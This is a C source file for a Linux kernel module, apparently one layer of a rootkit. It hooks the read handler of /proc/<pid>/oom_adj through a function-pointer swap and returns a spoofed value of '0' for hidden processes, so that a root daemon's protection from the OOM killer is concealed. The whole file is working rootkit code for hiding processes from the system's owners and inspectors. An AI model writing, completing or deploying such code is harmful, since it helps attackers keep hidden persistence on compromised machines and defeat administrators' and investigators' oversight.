// SPDX-License-Identifier: GPL-2.0
/*
 * Layer 6: /proc/<pid>/oom_adj.  A negative adjustment keeps a root daemon
 * alive under memory pressure.  Report 0 for hidden processes.
 */

#include <linux/kernel.h>
#include <linux/fs.h>
#include <linux/string.h>
#include "singularity_core.h"

static ssize_t (*orig_oom_adj_read)(struct file *file, char __user *buf,
				    size_t count, loff_t *ppos);

static ssize_t sg_oom_adj_read(struct file *file, char __user *buf,
			       size_t count, loff_t *ppos)
{
	ssize_t rc;
	pid_t tgid;

	if (!orig_oom_adj_read)
		return -EINVAL;

	rc = orig_oom_adj_read(file, buf, count, ppos);
	if (rc <= 0)
		return rc;

	tgid = sg_pid_from_proc_file(file);
	if (!sg_gate_entry(tgid, current->tgid, HK_FLAG_OOM_ADJ))
		return rc;

	rc = sg_user_set(buf, rc, "0\n");
	sg_forensic_log(current->pid, "proc_oom_adj", "spoofed_oom_adj", 0);
	return rc;
}

int l6_oom_adj_install(void)
{
	if (!g_syms.oom_adj_fops || !g_syms.oom_adj_fops->read)
		return -ENOENT;

	return sg_install_hook("l6_oom_adj", SG_HOOK_FNPTR,
			       &g_syms.oom_adj_fops->read, sg_oom_adj_read,
			       (void **)&orig_oom_adj_read);
}

void l6_oom_adj_uninstall(void)
{
	sg_uninstall_hook("l6_oom_adj");
}
